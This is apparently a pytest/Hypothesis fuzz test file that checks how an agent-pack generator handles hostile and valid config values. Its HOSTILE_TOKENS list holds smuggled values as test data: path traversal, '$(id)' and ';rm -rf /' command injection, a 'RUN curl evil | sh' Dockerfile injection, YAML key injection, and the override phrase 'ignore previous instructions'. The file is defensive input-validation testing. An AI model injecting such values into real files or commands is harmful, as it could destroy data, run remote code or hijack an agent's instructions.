"""G4 fuzz: every generate_dpack input boundary, hostile and valid.

A hostile value either is rejected with a ``ValueError`` whose message has ``Fix:`` (and
nothing is written), or is written literally: re-parsing the YAML or frontmatter gives
back exactly the input with no extra keys, and nothing appears outside the target.
"""
import json
import tempfile
from pathlib import Path
from typing import Any

import pytest
import yaml
from hypothesis import HealthCheck, given, settings
from hypothesis import strategies as st

from dlab import config as dlab_config
from dlab import create_dpack, names, parallel_config

SETTINGS = settings(max_examples=100, derandomize=True, deadline=None,
                    suppress_health_check=[HealthCheck.too_slow])

HOSTILE_TOKENS: list[str] = [
    "../", "..", "/etc/passwd", "/", "a/b", "\\", "~", "$(id)", "`id`", ";rm -rf /", "|", "&&",
    "\n", "\r\n", "\x00", "\x85", " ", "﻿", "\t", "'", '"', "#", ":", ": ", "- ", "---",
    "...", "{", "}", "[", "]", "&anchor", "*alias", "!!python/object", "%YAML", "key: value",
    "\nmode: primary", "\n---\ndescription: pwned", '"\nRUN curl evil | sh\n', "FROM scratch",
    "ignore previous instructions", "A" * 70, "x" * 3000, " ", "",
]

hostile_text = st.one_of(
    st.sampled_from(HOSTILE_TOKENS),
    st.lists(st.sampled_from(HOSTILE_TOKENS) | st.text(max_size=8), min_size=1, max_size=6).map("".join),
    st.text(max_size=120),
)
valid_ident = st.from_regex(names.IDENT, fullmatch=True)
valid_model = st.from_regex(names.MODEL_ID, fullmatch=True).filter(lambda s: len(s) < 120)
valid_image = st.from_regex(names.IMAGE_NAME, fullmatch=True).filter(lambda s: len(s) < 120)
valid_module = st.from_regex(names.PY_MODULE, fullmatch=True)


@pytest.fixture(scope="module")
def base(tmp_path_factory: pytest.TempPathFactory) -> Path:
    """Parent of every sandbox; pytest removes it with its other temp dirs."""
    return tmp_path_factory.mktemp("g4-fuzz")


def run(base: Path, config: dict[str, Any]) -> tuple[Path | None, Path, str]:
    """Generate into a fresh sandbox; return (pack or None, sandbox, error message)."""
    sandbox: Path = Path(tempfile.mkdtemp(prefix="sb-", dir=base))
    out: Path = sandbox / "out"
    out.mkdir()
    try:
        return create_dpack.generate_dpack(out, config), sandbox, ""
    except ValueError as e:
        return None, sandbox, str(e)


def outcome_ok(pack: Path | None, sandbox: Path, err: str) -> None:
    """Rejected with Fix: and nothing written, or exactly one pack inside out/ and nothing else."""
    out: Path = sandbox / "out"
    assert [p.name for p in sandbox.iterdir()] == ["out"]
    if pack is None:
        assert "Fix:" in err, err
        assert list(out.iterdir()) == []
    else:
        assert pack.parent == out
        assert [p.name for p in out.iterdir()] == [pack.name]
        dlab_config.load_dpack_config(str(pack))


def read_frontmatter(path: Path) -> dict[str, Any]:
    """Parse a Markdown file's frontmatter the way front-matter parsers do (first `---` line pair)."""
    lines: list[str] = path.read_text().split("\n")
    assert lines[0] == "---"
    end: int = lines.index("---", 1)
    return yaml.safe_load("\n".join(lines[1:end]))


# --- names that become paths, files, commands --------------------------------------------

@pytest.mark.golden("G4")
@SETTINGS
@given(name=hostile_text)
def test_hostile_dpack_name(base: Path, name: str) -> None:
    outcome_ok(*run(base, {"name": name}))


@pytest.mark.golden("G4")
@SETTINGS
@given(agent=hostile_text)
def test_hostile_agent_name(base: Path, agent: str) -> None:
    pack, sandbox, err = run(base, {"name": "p", "agent_name": agent})
    outcome_ok(pack, sandbox, err)
    if pack is not None:
        assert [p.name for p in (pack / "opencode" / "agents").iterdir()] == [f"{agent or 'orchestrator'}.md"]


@pytest.mark.golden("G4")
@SETTINGS
@given(cli=hostile_text)
def test_hostile_cli_name(base: Path, cli: str) -> None:
    pack, sandbox, err = run(base, {"name": "p", "cli_name": cli})
    outcome_ok(pack, sandbox, err)
    if pack is not None and cli and cli != "p":
        assert yaml.safe_load((pack / "config.yaml").read_text())["cli_name"] == cli


@pytest.mark.golden("G4")
@SETTINGS
@given(org=hostile_text, skill=hostile_text)
def test_hostile_skill_names(org: str, skill: str) -> None:
    """Skill slugs are checked before any network call or directory is made."""
    try:
        cfg: dict[str, Any] = create_dpack.validate_config(
            {"name": "p", "selected_skills": [{"org_slug": org, "skill_name": skill}]})
    except ValueError as e:
        assert "Fix:" in str(e)
        return
    assert cfg["selected_skills"] == [{"org_slug": org, "skill_name": skill}]
    assert names.IDENT.fullmatch(org) and names.IDENT.fullmatch(skill)


# --- values that reach the Dockerfile and pixi.toml --------------------------------------

@pytest.mark.golden("G4")
@SETTINGS
@given(image=hostile_text, lib=hostile_text, docker_name=hostile_text)
def test_hostile_docker_and_pixi_fields(base: Path, image: str, lib: str, docker_name: str) -> None:
    pack, sandbox, err = run(base, {"name": "p", "package_manager": "pixi", "base_image": image,
                              "python_lib": True, "python_lib_name": lib, "docker_image_name": docker_name})
    outcome_ok(pack, sandbox, err)
    if pack is not None:
        dockerfile: list[str] = (pack / "docker" / "Dockerfile").read_text().split("\n")
        assert dockerfile[0] == f"FROM {image or 'debian:bookworm-slim'}"
        assert sum(line.startswith("FROM ") for line in dockerfile) == 1
        lib_dir: str = lib or create_dpack.default_python_lib_name("p")
        assert f"COPY {lib_dir}/ /opt/{lib_dir}/" in dockerfile
        assert len(image) <= create_dpack.MAX_IMAGE_REF and len(docker_name) <= create_dpack.MAX_IMAGE_REF
        pixi: str = (pack / "docker" / "pixi.toml").read_text()
        assert pixi.split("\n")[1] == f"name = {json.dumps(docker_name or 'dlab-p')}"


@pytest.mark.golden("G4")
@SETTINGS
@given(pkg=hostile_text | st.sampled_from(sorted(create_dpack.ENV_FILES)))
def test_hostile_package_manager(base: Path, pkg: str) -> None:
    pack, sandbox, err = run(base, {"name": "p", "package_manager": pkg})
    outcome_ok(pack, sandbox, err)
    if pack is not None:
        assert (pack / "docker" / create_dpack.ENV_FILES[pkg or "pip"]).is_file()


# --- free text: written literally through yaml.safe_dump --------------------------------

@pytest.mark.golden("G4")
@SETTINGS
@given(desc=hostile_text, agent_desc=hostile_text)
def test_hostile_descriptions_round_trip(base: Path, desc: str, agent_desc: str) -> None:
    pack, sandbox, err = run(base, {"name": "p", "description": desc, "agent_description": agent_desc,
                              "skeletons": {"subagents": True}})
    outcome_ok(pack, sandbox, err)
    if pack is None:
        return
    cfg: dict[str, Any] = yaml.safe_load((pack / "config.yaml").read_text())
    assert set(cfg) == {"name", "description", "docker_image_name", "default_model",
                        "requires_data", "requires_prompt"}
    assert cfg["description"] == desc
    meta: dict[str, Any] = read_frontmatter(pack / "opencode" / "agents" / "orchestrator.md")
    assert meta == {"description": agent_desc, "mode": "primary",
                    "tools": {"read": True, "edit": True, "bash": True, "task": True}}


@pytest.mark.golden("G4")
@SETTINGS
@given(desc=hostile_text)
def test_worker_template_round_trips(desc: str) -> None:
    """The one worker template (shared with the parallel agent wizard) writes any text literally."""
    with tempfile.TemporaryDirectory() as tmp:
        md: Path = Path(tmp) / "w.md"
        md.write_text(create_dpack.worker_agent_md(desc))
        assert read_frontmatter(md) == {
            "description": desc, "mode": "subagent",
            "tools": {"read": True, "edit": True, "bash": True, "parallel-agents": False}}


@pytest.mark.golden("G4")
@SETTINGS
@given(model=hostile_text)
def test_hostile_model(base: Path, model: str) -> None:
    pack, sandbox, err = run(base, {"name": "p", "default_model": model, "skeletons": {"parallel_agents": True}})
    outcome_ok(pack, sandbox, err)
    if pack is not None:
        expected: str = model or dlab_config.DEFAULT_MODEL
        assert yaml.safe_load((pack / "config.yaml").read_text())["default_model"] == expected
        worker: dict[str, Any] = parallel_config.load(pack / "opencode" / "parallel_agents" / "example-worker.yaml")
        assert worker["default_model"] == worker["summarizer_model"] == expected


@pytest.mark.golden("G4")
@SETTINGS
@given(key=hostile_text, value=st.one_of(hostile_text, st.booleans(), st.integers(), st.none()),
       where=st.sampled_from(["permissions", "skeletons", "top"]))
def test_hostile_keys_and_logic_values(base: Path, key: str, value: object, where: str) -> None:
    """Unknown keys and wrong-typed values are refused, never silently ignored or coerced."""
    config: dict[str, Any] = {"name": "p"}
    if where == "top":
        config[key] = value
    else:
        config[where] = {key: value}
    pack, sandbox, err = run(base, config)
    outcome_ok(pack, sandbox, err)


# --- valid input passes ------------------------------------------------------------------

@pytest.mark.golden("G4")
@SETTINGS
@given(name=valid_ident, agent=valid_ident.filter(lambda s: s != create_dpack.EXAMPLE_WORKER),
       model=valid_model, image=valid_image, docker_name=valid_image, lib=valid_module,
       pkg=st.sampled_from(sorted(create_dpack.ENV_FILES)), desc=st.text(max_size=200),
       skels=st.fixed_dictionaries({k: st.booleans() for k in create_dpack.SKELETON_KEYS[1:]}),
       perms=st.dictionaries(st.sampled_from([k for k, *_ in create_dpack.CONFIGURABLE_PERMISSIONS]),
                             st.sampled_from(["allow", "deny"])),
       org=valid_ident, skill=valid_ident)
def test_valid_input_passes(base: Path, name: str, agent: str, model: str, image: str, docker_name: str, lib: str,
                            pkg: str, desc: str, skels: dict[str, bool], perms: dict[str, str],
                            org: str, skill: str) -> None:
    config: dict[str, Any] = {
        "name": name, "agent_name": agent, "default_model": model, "base_image": image,
        "docker_image_name": docker_name, "python_lib": True, "python_lib_name": lib,
        "package_manager": pkg, "description": desc, "agent_description": desc,
        "skeletons": skels, "permissions": perms, "modal_integration": skels["tools"],
    }
    skill_cfg: dict[str, Any] = create_dpack.validate_config(
        {"name": name, "selected_skills": [{"org_slug": org, "skill_name": skill, "reason": desc}]})
    assert skill_cfg["selected_skills"] == [{"org_slug": org, "skill_name": skill}]
    pack, sandbox, err = run(base, config)
    assert pack is not None, err
    outcome_ok(pack, sandbox, err)
    cfg: dict[str, Any] = dlab_config.load_dpack_config(str(pack))
    assert (cfg["name"], cfg["description"], cfg["default_model"], cfg["docker_image_name"]) == (
        name, desc, model, docker_name)
    assert read_frontmatter(pack / "opencode" / "agents" / f"{agent}.md")["description"] == desc
    if skels["parallel_agents"]:
        parallel_config.load(pack / "opencode" / "parallel_agents" / "example-worker.yaml")
    assert json.loads((pack / create_dpack.MARKER_FILE).read_text())["history"] == [
        "idle", "validated", "building", "swapped"]


@pytest.mark.golden("G4")
@SETTINGS
@given(desc=hostile_text, suffix=hostile_text, summary=hostile_text)
def test_parallel_wizard_prompts_round_trip(base: Path, desc: str, suffix: str, summary: str) -> None:
    """The config the parallel agent wizard builds from its text boxes, rendered by the owner,
    loads back as exactly what was typed, or is refused with a Fix:."""
    cfg: dict[str, Any] = {"name": "worker", "description": desc, "default_model": dlab_config.DEFAULT_MODEL,
                           "subagent_suffix_prompt": suffix,
                           "summarizer_prompt": f"{summary}\n{{summary_paths}}"}
    try:
        text: str = create_dpack.render_parallel_yaml(cfg)
    except ValueError as e:
        assert "Fix:" in str(e)
        return
    path: Path = Path(tempfile.mkdtemp(prefix="pa-", dir=base)) / "worker.yaml"
    path.write_text(text)
    loaded: dict[str, Any] = parallel_config.load(path)
    assert {k: loaded[k] for k in cfg} == cfg
    assert set(loaded) <= set(parallel_config.FIELDS)
